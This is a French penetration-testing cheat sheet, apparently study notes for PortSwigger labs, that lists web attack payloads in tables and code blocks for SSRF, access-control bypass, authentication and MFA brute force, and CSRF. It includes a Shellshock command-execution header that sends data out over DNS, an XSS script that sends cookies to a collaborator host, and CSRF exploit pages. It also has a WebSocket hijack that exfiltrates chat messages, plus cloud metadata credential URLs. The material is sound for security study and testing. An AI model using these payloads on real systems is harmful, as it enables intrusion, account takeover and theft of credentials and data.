Aucun payload consigné pour l'instant (bypass d'extension, fichier de configuration, path traversal dans le nom, signature de contenu, race condition). Les techniques s'ajoutent ici une par une, avec le même gabarit, au fur et à mesure de l'étude.

## SSRF

Note détaillée : [[SSRF]] ; fiches : [[SSRF-serveur-local]], [[SSRF-systemes-back-end]], [[SSRF-filtre-liste-noire]], [[SSRF-filtre-liste-blanche]], [[SSRF-redirection-ouverte]], [[SSRF-aveugle]], [[SSRF-surfaces-cachees]]

**Quand l'utiliser** : l'application récupère une adresse fournie ou influençable par l'utilisateur (paramètre contenant une URL, header, import, génération de document).
**Détection** : comparer la réponse pour la valeur d'origine, l'hôte local et un hôte inexistant ; une interaction DNS reçue confirme que le serveur résout l'adresse.

Dans les payloads, le paramètre s'écrit `<PARAM>=<valeur>` ; seule la valeur est donnée quand le paramètre est évident.

### SSRF - Cibles locales

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| SSR-1 | Serveur local | Contenu de l'interface d'administration | Bloqué si un filtre vise le mot localhost |
| SSR-2 | Autre port local | Réponse différente selon le port | Balayage lent |
| SSR-3 | Chemins sensibles | Réponse différente de 404 | Dépend de la technologie |
| SSR-4 | Système back-end | Voir la section Balayage interne | Le paramètre contient l'URL complète |

```text
# SSR-1 ssrf serveur local
<PARAM>=http://localhost/admin
# SSR-1 ssrf serveur local forme numerique
<PARAM>=http://127.0.0.1/admin
# SSR-2 ssrf serveur local port
http://localhost:<N>/admin
# SSR-3 ssrf serveur local chemin
http://localhost/console
# SSR-3 ssrf serveur local chemin
http://localhost/actuator
# SSR-4 ssrf systeme back-end
<PARAM>=http://192.168.0.1:8080/admin
```

Pour SSR-2, les ports courants sont 80, 8080, 8000 et 8443. Dans le HTML de l'interface trouvée, relever l'URL de l'action à déclencher : elle se rejoue avec la même méthode (souvent GET).

### SSRF - Balayage interne

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| SSR-5 | Dernier octet inconnu | Un seul statut différent, souvent 200 | Intruder, payload Numbers de 1 à 255 ; trier par statut |
| SSR-6 | Autres plages privées | Statut ou durée différents | Espace à balayer large |
| SSR-7 | Port inconnu | Statut ou durée différents | Bruit élevé |
| SSR-8 | Aucune réponse visible | Rapide avec erreur : hôte atteint ; lent : hôte filtré | Interprétation incertaine |

```text
# SSR-5 balayage dernier octet
http://192.168.0.§1§:8080/admin
# SSR-6 balayage plage 10
http://10.0.0.§1§/
# SSR-6 balayage plage 172
http://172.16.0.§1§/
# SSR-7 balayage ports
http://192.168.0.1:§80§/
```

### SSRF - Représentations d'adresse

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| SSR-9 | Blocklist qui bloque 127.0.0.1 | La page d'accueil s'affiche | Le client HTTP doit accepter la forme abrégée |
| SSR-10 | Même cas, forme décimale | Idem | Dépend de l'analyseur du serveur |
| SSR-11 | Même cas, octal et hexadécimal | Idem | Certains analyseurs ne lisent pas l'octal |
| SSR-12 | Même cas, IPv6 | Idem | Le service doit écouter en IPv6 |
| SSR-13 | Même cas, adresse nulle | Idem | Comportement variable selon le système |

```text
# SSR-9 adresse abregee
http://127.1/
# SSR-10 adresse decimale
http://2130706433/
# SSR-11 adresse octale
http://017700000001/
# SSR-11 adresse hexadecimale
http://0x7f000001/
# SSR-12 adresse ipv6
http://[::1]/
# SSR-13 adresse nulle
http://0/
# SSR-13 adresse nulle
http://0.0.0.0/
```

### SSRF - Bypass de blocklist

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| SSR-14 | Chemin bloqué | Le chemin passe | Double encodage d'une lettre ; suppose un décodage en deux temps |
| SSR-15 | Chemin bloqué | Le chemin passe | Encodage simple ; souvent décodé aussi par le filtre |
| SSR-16 | Chemin bloqué | Le chemin passe | Variation de casse ; chemins sensibles à la casse sur beaucoup de serveurs |
| SSR-17 | Nom qui résout vers 127.0.0.1 | Page locale | Domaine d'exemple de la documentation PortSwigger ; son comportement peut changer |
| SSR-18 | Redirection depuis une URL contrôlée | La redirection est suivie | Codes 301, 302, 303 ou 307 ; le client doit suivre les redirections |

```text
# SSR-14 chemin double encodage
http://127.1/%2561dmin
# SSR-15 chemin encodage simple
http://127.1/%61dmin
# SSR-16 chemin casse
http://127.1/ADMIN
# SSR-17 nom resolvant vers le bouclage
http://spoofed.burpcollaborator.net/
# SSR-17 nom resolvant vers le bouclage autre service
http://127.0.0.1.nip.io/
```

### SSRF - Bypass d'allowlist

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| SSR-19 | Le filtre lit la partie avant l'arobase comme l'hôte | Requête acceptée et arrivée sur l'hôte réel | Dépend de la différence d'analyse entre filtre et client |
| SSR-20 | Même idée, avec mot de passe factice | Idem | Idem |
| SSR-21 | Le filtre cherche la valeur attendue n'importe où | Acceptée si le fragment n'est pas traité par le filtre | Beaucoup de filtres bloquent le dièse |
| SSR-22 | Filtre sur préfixe ou sous-chaîne | Acceptée si la correspondance est lâche | Nécessite un domaine contrôlé |
| SSR-23 | Divergence de décodage entre filtre et client | Acceptée une fois encodée, refusée en clair | Dépend du nombre de décodages |

```text
# SSR-19 allowlist arobase
https://<HOTEATTENDU>@<HOTEEXTERNE>/
# SSR-20 allowlist identifiants
https://<HOTEATTENDU>:fakepassword@<HOTEEXTERNE>
# SSR-21 allowlist fragment
https://<HOTEEXTERNE>#<HOTEATTENDU>
# SSR-22 allowlist sous-domaine
https://<HOTEATTENDU>.<HOTEEXTERNE>
# SSR-23 allowlist encodage arobase et dieze
http://localhost:80%2523@<HOTEATTENDU>/admin
```

### SSRF - Open redirect

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| SSR-24 | Chemin relatif accepté par le filtre, open redirect via un paramètre de l'application | Page interne renvoyée | Le client doit suivre la redirection |
| SSR-25 | Test préalable de la redirection | Interaction ou header Location | Vérifie que la redirection mène vers un domaine externe |

```text
# SSR-24 open redirect vers hote interne
<PARAM>=/product/nextProduct?path=http://192.168.0.12:8080/admin
# SSR-25 open redirect test externe
<CHEMIN>/redirect?url=http://<COLLAB>
```

### SSRF - Blind

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| SSR-26 | Logiciel d'analyse qui récupère le Referer | Interactions DNS puis HTTP | Traitement asynchrone : attendre puis relever les interactions |
| SSR-27 | Paramètre contenant une URL, sans réponse visible | Interaction DNS et HTTP | Dans les labs, serveur public par défaut seulement |
| SSR-28 | Headers que le serveur peut résoudre | Interaction DNS | Dépend de l'infrastructure |
| SSR-29 | Cible interne par le header | Effets de bord seulement | Blind SSRF ; balayer le dernier octet |
| SSR-30 | Balayage avec un payload dans un header de navigateur | Interaction reçue avec le nom d'utilisateur en sous-domaine | Payload de type command injection par header ; adresse interne dans le Referer |

Un DNS seul sans requête HTTP peut indiquer un filtrage du HTTP sortant ou une simple validation préalable.

```text
# SSR-26 blind referer
Referer: http://<COLLAB>
# SSR-27 blind parametre url
<PARAM>=http://<COLLAB>/
# SSR-28 blind header host
Host: <COLLAB>
# SSR-28 blind header forwarded host
X-Forwarded-Host: <COLLAB>
# SSR-29 blind referer interne
Referer: http://192.168.0.<N>:8080/
# SSR-29 blind host interne
Host: <HOTE>
# SSR-30 blind payload dans user-agent
User-Agent: () { :; }; /usr/bin/nslookup $(whoami).<COLLAB>
```

Pour relever les interactions, voir [[#Outils Burp - Collaborator]]. Autres surfaces : champ XML, webhook, génération de PDF.

### SSRF - Métadonnées cloud

Cible réelle seulement, hors programme des labs habituels. Preuve minimale : ne pas extraire en masse des données sensibles.

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| SSR-31 | AWS, métadonnées version 1 | Liste de clés | La version 2 exige un token obtenu par PUT, souvent infaisable en GET seul |
| SSR-32 | AWS, identifiants du rôle | Nom du rôle puis identifiants temporaires | Données très sensibles |
| SSR-33 | Google Cloud | Réponse seulement avec le header Metadata-Flavor | Header non contrôlable via une SSRF simple |
| SSR-34 | Azure | Réponse seulement avec le header Metadata | Idem |
| SSR-35 | Autres schémas | Lecture de fichier ou octets bruts | Rarement acceptés par le client |

```text
# SSR-31 metadonnees aws
http://169.254.169.254/latest/meta-data/
# SSR-32 metadonnees aws identifiants
http://169.254.169.254/latest/meta-data/iam/security-credentials/
# SSR-33 metadonnees google
http://metadata.google.internal/computeMetadata/v1/
# SSR-33 metadonnees google header
Metadata-Flavor: Google
# SSR-34 metadonnees azure
http://169.254.169.254/metadata/instance?api-version=2021-02-01
# SSR-34 metadonnees azure header
Metadata: true
# SSR-35 schema fichier
file://
# SSR-35 schema gopher
gopher://
# SSR-35 schema dict
dict://
```

## Access control

Note détaillée : [[Access-control]] ; fiches : [[Access-control-fonctionnalite-non-protegee]], [[Access-control-parametre-utilisateur]], [[Access-control-escalade-horizontale]], [[Access-control-idor]], [[Access-control-contournement-plateforme]], [[Access-control-processus-multi-etapes-et-referer]]

**Quand l'utiliser** : une fonction ou une donnée doit être réservée à un rôle ou à un propriétaire, et le contrôle est faible ou absent.
**Détection** : rejouer chaque requête sensible sans session, avec une session de faible privilège et avec une session d'administrateur, puis comparer le statut et la longueur. Lire aussi le corps des réponses de redirection.

### Access control - Accès direct

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| ACC-1 | Fonction d'administration non liée dans l'interface | Contenu d'administration (statut 200) | Une page peut s'afficher sans que l'action soit autorisée : tester l'action |
| ACC-2 | Cartographie initiale | Chemins sensibles listés | Le fichier peut être vide ou factice ; regarder aussi le JavaScript et les commentaires HTML |
| ACC-3 | Corps d'une réponse de redirection | Données sensibles dans le corps | Le navigateur masque le corps : utiliser Burp |

```text
# ACC-1 acces direct
/admin
# ACC-1 acces direct
/administrator
# ACC-1 acces direct
/manage
# ACC-1 acces direct
/console
# ACC-2 cartographie robots
/robots.txt
# ACC-2 cartographie sitemap
/sitemap.xml
```

### Access control - Paramètres et cookies

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| ACC-4 | Rôle contrôlable côté client dans la chaîne de requête | Changement de contenu ou de droits | Dépend du nom exact du paramètre |
| ACC-5 | Cookie en clair portant un drapeau de rôle | Fonction d'administration accessible | Échoue si le cookie est signé ou chiffré |
| ACC-6 | Réponse JSON qui montre déjà un champ de rôle | Champ accepté, rôle changé | Affectation de masse ; le serveur peut ignorer les champs inconnus |
| ACC-7 | Filtrage par format de contenu | Champ pris en compte | Passer du JSON au formulaire |
| ACC-8 | Token de session | Champ de rôle lisible | Base64 ou JWT ; la signature empêche la modification |

```text
# ACC-4 parametre role
?admin=true
# ACC-4 parametre role
?role=1
# ACC-4 parametre role
?role=admin
# ACC-4 parametre role
?isAdmin=1
# ACC-5 cookie role
Cookie: Admin=true
# ACC-6 affectation de masse json
"roleid":2
# ACC-6 affectation de masse json
"role":"admin"
```

### Access control - Identifiants

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| ACC-9 | Identifiant numérique dans l'URL | Données d'un autre utilisateur | À tester avec un compte différent ; le contrôle de propriété côté serveur l'empêche |
| ACC-10 | Identifiant lisible | Données de l'autre utilisateur | Même remarque |
| ACC-11 | Fichiers statiques à nom séquentiel | Contenu d'un autre utilisateur | Décrémenter ou incrémenter le numéro |
| ACC-12 | Identifiant dans le corps, un header ou un cookie | Réponse d'un autre utilisateur | Plus d'endroits à tester |
| ACC-13 | Identifiants imprévisibles mais exposés | Identifiant de la cible trouvé dans une page publique | Chercher dans articles, commentaires et profils |
| ACC-14 | Compte d'administrateur visé | Valeur d'un champ sensible dans le HTML | La donnée peut être masquée visuellement mais présente dans le source |

```text
# ACC-9 identifiant numerique
?id=123
# ACC-9 identifiant numerique voisin
?id=124
# ACC-9 identifiant numerique
?id=1
# ACC-10 identifiant lisible
?id=<UTILISATEUR>
# ACC-11 fichier sequentiel
/download-transcript/1.txt
# ACC-14 identifiant administrateur
?id=administrator
```

Pour parcourir une plage d'identifiants, voir [[#Outils Burp - Intruder]].

### Access control - Méthode HTTP

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| ACC-15 | Règle de contrôle liée à une méthode | Passage de 401 ou 403 à 200 | Ne pas se limiter au verbe utilisé par l'interface ; une méthode alternative exige parfois un autre format de paramètre |
| ACC-16 | Frameworks qui acceptent la surcharge de méthode | Comportement de la méthode surchargée | Souvent désactivé |

```text
# ACC-15 changement de methode
GET
# ACC-15 changement de methode
POST
# ACC-15 changement de methode
PUT
# ACC-15 changement de methode
PATCH
# ACC-15 changement de methode
DELETE
# ACC-15 changement de methode
HEAD
# ACC-16 surcharge de methode
X-HTTP-Method-Override: PUT
# ACC-16 surcharge de methode parametre
_method=PUT
```

### Access control - Headers de réécriture

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| ACC-17 | Un front-end bloque l'URL, le serveur d'application lit le header | Réponse correspondant au chemin du header | Envoyer la requête sur la racine ; les paramètres de requête restent dans la ligne de requête réelle |
| ACC-18 | Variante de ACC-17 | Idem | Autre implémentation |
| ACC-19 | Vérifier la prise en compte du header | Réponse d'erreur venant de l'application | Ne prouve que la prise en compte, pas l'accès |
| ACC-20 | Règle liée à l'adresse source | Accès accordé | Généralement ignoré si non configuré |

```text
# ACC-17 reecriture url
GET /
X-Original-URL: /admin
# ACC-18 reecriture url variante
GET /
X-Rewrite-URL: /admin
# ACC-19 reecriture url test
X-Original-URL: /invalid
# ACC-20 adresse source
X-Forwarded-For: 127.0.0.1
```

### Access control - Variantes de chemin

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| ACC-21 | Règle de filtrage par correspondance exacte | Passage du refus à 200 | Dépend de la normalisation du serveur |
| ACC-22 | Action sur un chemin avec paramètre | Action exécutée | Variantes appliquées à l'adresse de l'action |

```text
# ACC-21 variante de chemin casse
/Admin
# ACC-21 variante de chemin casse
/ADMIN/deleteUser
# ACC-21 variante de chemin barre finale
/admin/
# ACC-21 variante de chemin double barre
/admin//
# ACC-21 variante de chemin extension
/admin.json
# ACC-21 variante de chemin point virgule
/admin;x
# ACC-21 variante de chemin encodage
/%61dmin
# ACC-21 variante de chemin point
/./admin
# ACC-22 variante de chemin action
/admin/deleteUser/
# ACC-22 variante de chemin action
/admin/deleteUser.anything
```

### Access control - Referer

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| ACC-23 | Contrôle fondé sur la provenance | Refus sans le header, succès avec une valeur attendue | Le serveur peut contrôler l'origine complète |

```text
# ACC-23 referer
Referer: https://<HOTE>/admin
```

## Authentication

Note détaillée : [[Authentication]] ; fiches : [[Auth-brute-force-identifiants]], [[Auth-contournement-blocage]], [[Auth-http-basic]], [[Auth-maintien-connexion]], [[Auth-reinitialisation-mot-de-passe]], [[Auth-modification-mot-de-passe]]

**Quand l'utiliser** : un formulaire de connexion, de réinitialisation ou de changement de mot de passe, ou un cookie de session persistant, est faible.
**Détection** : comparer entre un nom invalide et un mot de passe invalide la longueur, le statut, le texte, le temps de réponse et les headers de réponse (Set-Cookie, Location).

### Authentication - Énumération de comptes

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| AUT-1 | Noms d'utilisateur à tester en priorité | Réponse différente pour un nom valide | Tri par longueur de réponse dans Intruder |
| AUT-2 | Réponses presque identiques | Une réponse avec une différence minime (par exemple un point final manquant) | Grep - Extract sur le message d'erreur |
| AUT-3 | Hachage exécuté seulement si le nom existe | Temps de réponse nettement plus long | Un blocage par IP demande un bypass en parallèle |
| AUT-4 | Account lockout après plusieurs essais | Message d'account lockout sur un seul nom | Cluster bomb avec Null payloads répétés 5 fois ; provoque un account lockout sur de vrais comptes sur une cible réelle |
| AUT-5 | Inscription ou mot de passe oublié | Message de nom déjà utilisé ou message différent | Souvent uniformisé |

```text
# AUT-1 noms a tester
admin
# AUT-1 noms a tester
administrator
# AUT-1 noms a tester
prenom.nom@domaine
# AUT-3 mot de passe tres long
<100 caracteres ou plus>
```

### Authentication - Mots de passe

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| AUT-6 | Politique de complexité | Redirection (302) pour le bon mot de passe | Mutations prévisibles ; substitutions de lettres : o par 0, a par 4, e par 3 |
| AUT-7 | Account lockout par compte | Redirection sur un nom | Un mot de passe, plusieurs noms (password spraying) |
| AUT-8 | Corps JSON, rate limiting par requête | Connexion réussie en une requête | Tous les candidats dans un tableau |

```text
# AUT-6 mot de passe predictible
Password1!
# AUT-6 mot de passe predictible
Passw0rd
# AUT-6 mot de passe predictible
<MOTCLE><ANNEE>!
# AUT-8 mot de passe tableau json
"password":["123456","password","qwerty"]
```

### Authentication - Bypass de l'account lockout

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| AUT-9 | L'adresse IP est lue dans un header | Plus de blocage quand la valeur change | Ne fonctionne pas si un proxy réécrit le header |
| AUT-10 | Même cas, autres headers | Idem | Si le premier est ignoré |
| AUT-11 | Compteur remis à zéro après un succès | Aucun blocage sur les essais | Alterner un identifiant valide et un candidat avec Pitchfork et une requête simultanée |

```text
# AUT-9 blocage ip header
X-Forwarded-For: <IP>
# AUT-10 blocage ip header
X-Real-IP: <IP>
# AUT-10 blocage ip header
X-Client-IP: <IP>
# AUT-10 blocage ip header
True-Client-IP: <IP>
# AUT-10 blocage ip header
Forwarded: for=<IP>
# AUT-11 alternance compte valide
username=<UTILISATEUR>&password=<VALEUR>
```

Pour AUT-9, un script qui change l'adresse à chaque requête figure dans [[#Outils Burp - Turbo Intruder]]. L'alternance de AUT-11 se règle dans [[#Outils Burp - Intruder]].

### Authentication - Réinitialisation

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| AUT-12 | Lien de réinitialisation construit depuis le header | Requête de la victime dans le journal de l'exploit server, avec le token | Tester aussi X-Forwarded-Server et X-Host ; la victime doit cliquer |
| AUT-13 | Token non revalidé | La requête réussit encore | Supprimer le token de l'URL et du corps |
| AUT-14 | Champ d'identité modifiable dans le corps | Mot de passe de l'autre compte changé | Même famille que AUT-13 |
| AUT-15 | Changement de mot de passe avec mot de passe actuel | Un seul message différent selon le mot de passe actuel | Account lockout si les deux nouveaux mots de passe sont identiques ; le message `New passwords do not match` n'apparaît que si le candidat est correct |
| AUT-16 | Adresse e-mail dupliquée | Lien reçu pour un autre compte | Dépend du serveur |
| AUT-17 | Génération faible du token | Tokens successifs proches | Demander plusieurs tokens et les comparer |

```text
# AUT-12 reinitialisation header host
X-Forwarded-Host: <COLLAB>
# AUT-12 reinitialisation header host
X-Forwarded-Server: <COLLAB>
# AUT-12 reinitialisation header host
X-Host: <COLLAB>
# AUT-13 reinitialisation sans token
supprimer temp-forgot-password-token de l'URL et du corps
# AUT-15 changement mot de passe oracle
username=<UTILISATEUR>&current-password=§x§&new-password-1=123&new-password-2=abc
# AUT-16 reinitialisation email duplique
email=<VALEUR>&email=<VALEUR>
```

### Authentication - Cookie persistant

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| AUT-18 | Cookie de maintien de connexion | Structure lisible nom et condensat | Décoder en base64 ou en hexadécimal ; échoue si le cookie est signé ou aléatoire |
| AUT-19 | Forme base64 du nom et du condensat MD5 du mot de passe | Texte d'une page réservée à un utilisateur connecté | Payload processing d'Intruder : Hash MD5, Add prefix avec le nom puis deux-points, Encode Base64 ; Grep - Match sur un texte de page connectée |
| AUT-20 | XSS stocké | Requête de la victime avec le cookie dans le journal de l'exploit server | Le cookie HttpOnly bloque l'accès JavaScript ; condensat à craquer hors ligne |

```text
# AUT-19 cookie persistant forme
stay-logged-in=base64(<UTILISATEUR>:md5(<VALEUR>))
# AUT-20 vol de cookie xss
<script>document.location='//<COLLAB>/'+document.cookie</script>
```

```bash
# AUT-19 encoder
echo -n '<UTILISATEUR>:<VALEUR>' | base64
# AUT-19 decoder
echo '<VALEUR>' | base64 -d
# AUT-19 condensat md5
echo -n '<VALEUR>' | md5sum
```

### Authentication - HTTP Basic

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| AUT-21 | Réponse 401 avec le header WWW-Authenticate de type Basic | Nom et mot de passe en clair après décodage | Sans HTTPS ni HSTS, interception possible |
| AUT-22 | Brute force du header | 200 au lieu de 401 | Intruder avec Encode Base64 ; rate limiting ou blocage par IP possibles |

```text
# AUT-21 http basic
Authorization: Basic base64(<UTILISATEUR>:<VALEUR>)
```

## Multi-factor authentication

Note détaillée : [[Multi-factor-authentication]] ; fiches : [[MFA-acces-direct]], [[MFA-logique-defaillante]], [[MFA-brute-force-code]], [[MFA-reponse-et-secours]]

**Quand l'utiliser** : une connexion exige un second facteur (code à usage unique) après le mot de passe.
**Détection** : après la première étape, tester l'accès direct à une page réservée, regarder si l'identité est portée par un cookie modifiable, puis mesurer le rate limiting des essais du code.

### Multi-factor authentication - Bypass de l'étape

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| MFA-1 | Session déjà considérée comme connectée après l'étape 1 | Page de compte affichée | Naviguer vers l'URL réservée sans jamais soumettre le code |
| MFA-2 | Identité portée par un cookie entre les deux étapes | Le code est généré pour le compte visé, puis la redirection 302 suit le bon code | Le cookie de liaison d'identité s'appelle `verify` ; le rate limiting et la durée de vie du code restreignent l'attaque |
| MFA-3 | Flux parallèles : réinitialisation, OAuth, API mobile | Session ouverte sans code | Dépend de l'application |

```text
# MFA-1 acces direct apres etape 1
/my-account
# MFA-2 identite par cookie generation du code
GET /login2
Cookie: verify=<UTILISATEUR>
# MFA-2 identite par cookie soumission du code
POST /login2
Cookie: verify=<UTILISATEUR>
```

### Multi-factor authentication - Brute force du code

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| MFA-4 | Code à quatre ou six chiffres | Redirection (302) sur le bon code | Intruder, attaque Sniper, payload de type Numbers ; plusieurs passes peuvent être nécessaires |
| MFA-5 | La session est coupée après deux échecs | Idem | Macro de connexion et règle de gestion de session, avec une requête simultanée (voir l'annexe) |

```text
# MFA-4 brute force code quatre chiffres
0000-9999
# MFA-4 brute force code six chiffres
000000-999999
# MFA-5 brute force parametre du code
mfa-code=§0000§
```

Pour MFA-5, voir [[#Outils Burp - Resource pool et sessions]].

### Multi-factor authentication - Réponse manipulable

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| MFA-6 | La décision est prise côté client | Accès accordé | Surveiller la réponse de vérification ; rare |
| MFA-7 | Mécanismes de secours | Accès sans code | Codes de secours, cookie de confiance de l'appareil |

La valeur d'origine de la réponse est `"verified":false` ; la valeur à essayer est la suivante.

```text
# MFA-6 reponse de verification
"verified":true
```

## CSRF

Note détaillée : [[CSRF]] ; fiches : [[CSRF-bypass-jeton]], [[CSRF-bypass-samesite]], [[CSRF-bypass-referer]], [[CSRF-injection-cookie]]

**Quand l'utiliser** : une action state-changing (`change-email`, `change-password`, transfer, add-user) qui s'appuie sur un cookie de session envoyé automatiquement, sans jeton correctement lié ou avec une validation Referer faible.
**Détection** : en Burp Repeater, altérer puis supprimer le jeton, basculer POST en GET, supprimer puis forger le Referer. Un premier `302` sur une variante défensive désactivée signe la faille. Lire ensuite l'attribut `SameSite` du cookie session pour choisir le mode de livraison (`<img>`, form auto-submit, `document.location =`).

Placeholders propres à cette section : `<LAB>` pour `<lab-id>.web-security-academy.net`, `<EXPLOIT>` pour `<exploit-id>.exploit-server.net`, `<SIBLING>` pour un sous-domaine partageant l'eTLD+1 avec `<LAB>`. `<T>` est un jeton CSRF capturé, `<K>` la valeur d'un cookie annexe type `csrfKey`.

### CSRF - Exploit HTML de base

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| CSRF-B1 | POST sans jeton, cookie session `SameSite=None` | e-mail modifié chez la victime | sous-ressource suffit si `SameSite=None`, sinon basculer sur top-level |
| CSRF-B2 | Action acceptée en GET, cookie `SameSite=None` | `GET` cross-site visible dans les logs | ne part pas sur un cookie `Lax` ou `Strict` depuis `<img>` |
| CSRF-B3 | Action acceptée en GET, cookie `SameSite=Lax` | navigation top-level, cookie envoyé | inutile avec `Strict` |

```html
<!-- CSRF-B1 exploit POST auto-submit -->
<html><body>
  <form action="https://<LAB>/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="pwned@attacker-exploit.net">
  </form>
  <script>document.forms[0].submit();</script>
</body></html>
```

```html
<!-- CSRF-B2 exploit GET via img -->
<img src="https://<LAB>/my-account/change-email?email=pwned@attacker-exploit.net">
```

```html
<!-- CSRF-B3 exploit GET top-level via document.location -->
<script>
  document.location = "https://<LAB>/my-account/change-email?email=pwned@attacker-exploit.net";
</script>
```

### CSRF - Bypass du jeton

Détail et chaînage avec primitive d'injection cookie : [[CSRF-bypass-jeton]].

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| CSRF-J1 | Validation seulement en POST | `GET` sans jeton renvoie `302` | basculer sur `CSRF-B2` ou `CSRF-B3` |
| CSRF-J2 | Validation seulement si présent | POST sans paramètre `csrf` renvoie `302` | retirer entièrement le champ `csrf` de `CSRF-B1` |
| CSRF-J3 | Jeton non lié à la session | jeton d'un compte attaquant accepté avec le cookie victime | capturer le jeton attaquant frais, l'injecter dans le formulaire |
| CSRF-J4 | Jeton lié à un cookie annexe (`csrfKey`) | la paire `csrfKey` + `csrf` attaquant passe avec le cookie session victime | exige une primitive d'injection cookie ([[CSRF-injection-cookie]]) |
| CSRF-J5 | Double-submit (cookie `csrf` et paramètre `csrf` à la même valeur) | valeur arbitraire identique des deux côtés passe | exige une primitive d'injection cookie |

```html
<!-- CSRF-J3 jeton non-lie-session -->
<html><body>
  <form action="https://<LAB>/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="pwned@attacker-exploit.net">
    <input type="hidden" name="csrf" value="<T>">
  </form>
  <script>document.forms[0].submit();</script>
</body></html>
```

```html
<!-- CSRF-J4 jeton lie a csrfKey, injection via CRLF -->
<html><body>
  <form action="https://<LAB>/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="pwned@attacker-exploit.net">
    <input type="hidden" name="csrf" value="<T>">
  </form>
  <img src="https://<LAB>/?search=foo%0d%0aSet-Cookie:%20csrfKey=<K>%3b%20SameSite=None" onerror="document.forms[0].submit()">
</body></html>
```

```html
<!-- CSRF-J5 double-submit, injection via CRLF -->
<html><body>
  <form action="https://<LAB>/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="pwned@attacker-exploit.net">
    <input type="hidden" name="csrf" value="fake">
  </form>
  <img src="https://<LAB>/?search=foo%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None" onerror="document.forms[0].submit()">
</body></html>
```

### CSRF - Bypass SameSite

Détail et variantes : [[CSRF-bypass-samesite]].

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| CSRF-S1 | Cookie `SameSite=Lax`, framework qui lit `_method` | le serveur route sur le handler POST et ne vérifie pas le jeton | depuis une navigation top-level |
| CSRF-S2 | Cookie `SameSite=Strict`, gadget de redirection côté client | la cible émet une requête same-site vers son propre endpoint sensible | exige un paramètre contrôlé réutilisé dans `window.location` |
| CSRF-S3 | Cookie `SameSite=Strict`, XSS reflétée sur un sibling | la WebSocket ou le `fetch` depuis le sibling est same-site, cookie envoyé | combiner avec exfiltration vers `<EXPLOIT>/log` |

```html
<!-- CSRF-S1 lax via method override -->
<script>
  document.location = "https://<LAB>/my-account/change-email?_method=POST&email=pwned@attacker-exploit.net";
</script>
```

```html
<!-- CSRF-S2 strict via gadget client-side redirect -->
<script>
  document.location = "https://<LAB>/post/comment/confirmation?postId=1/../../my-account/change-email?email=pwned%40attacker-exploit.net%26submit=1";
</script>
```

```js
// CSRF-S3 strict via CSWSH, script injecte sur <SIBLING>
var ws = new WebSocket("wss://<LAB>/chat");
ws.onmessage = function(e) {
    fetch("https://<EXPLOIT>/exfil?d=" + encodeURIComponent(e.data));
};
ws.onopen = function() { ws.send("READY"); };
```

### CSRF - Bypass du Referer

Détail et variantes : [[CSRF-bypass-referer]].

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| CSRF-R1 | Absence du Referer tolérée | action exécutée sans Referer | `<meta name="referrer" content="no-referrer">` |
| CSRF-R2 | Validation par sous-chaîne, absence rejetée | Referer qui contient `<LAB>` en query | `unsafe-url` + `history.pushState` |
| CSRF-R3 | Validation par préfixe | Referer qui commence par `https://<LAB>` | lab domain en sous-domaine d'un domaine attaquant, hors PortSwigger |

```html
<!-- CSRF-R1 absence du Referer -->
<html>
<head><meta name="referrer" content="no-referrer"></head>
<body>
  <form action="https://<LAB>/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="pwned@attacker-exploit.net">
  </form>
  <script>document.forms[0].submit();</script>
</body>
</html>
```

```html
<!-- CSRF-R2 sous-chaine via unsafe-url + pushState -->
<html>
<head><meta name="referrer" content="unsafe-url"></head>
<body>
  <script>history.pushState("", "", "/?<LAB>");</script>
  <form action="https://<LAB>/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="pwned@attacker-exploit.net">
  </form>
  <script>document.forms[0].submit();</script>
</body>
</html>
```

### CSRF - Injection de cookie

Détail et portée : [[CSRF-injection-cookie]].

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| CSRF-C1 | CRLF reflété dans un header de réponse | `Set-Cookie` injecté apparaît sur sa propre ligne | filtres CR/LF récents à vérifier |
| CSRF-C2 | Pose + submit chaînés | formulaire envoyé après pose du cookie | `onerror` d'un `<img>` qui échoue à charger |
| CSRF-C3 | Pose depuis une XSS sur sibling | cookie posé avec `Domain=.parent.com` | nécessite une XSS fiable sur le sibling |

```http
# CSRF-C1 detection CRLF
GET /?search=foo%0d%0aSet-Cookie:%20canary=injected HTTP/1.1
```

```http
# CSRF-C1 pose csrfKey (ou csrf pour double-submit)
GET /?search=foo%0d%0aSet-Cookie:%20csrfKey=<K>%3b%20SameSite=None HTTP/1.1
```

```js
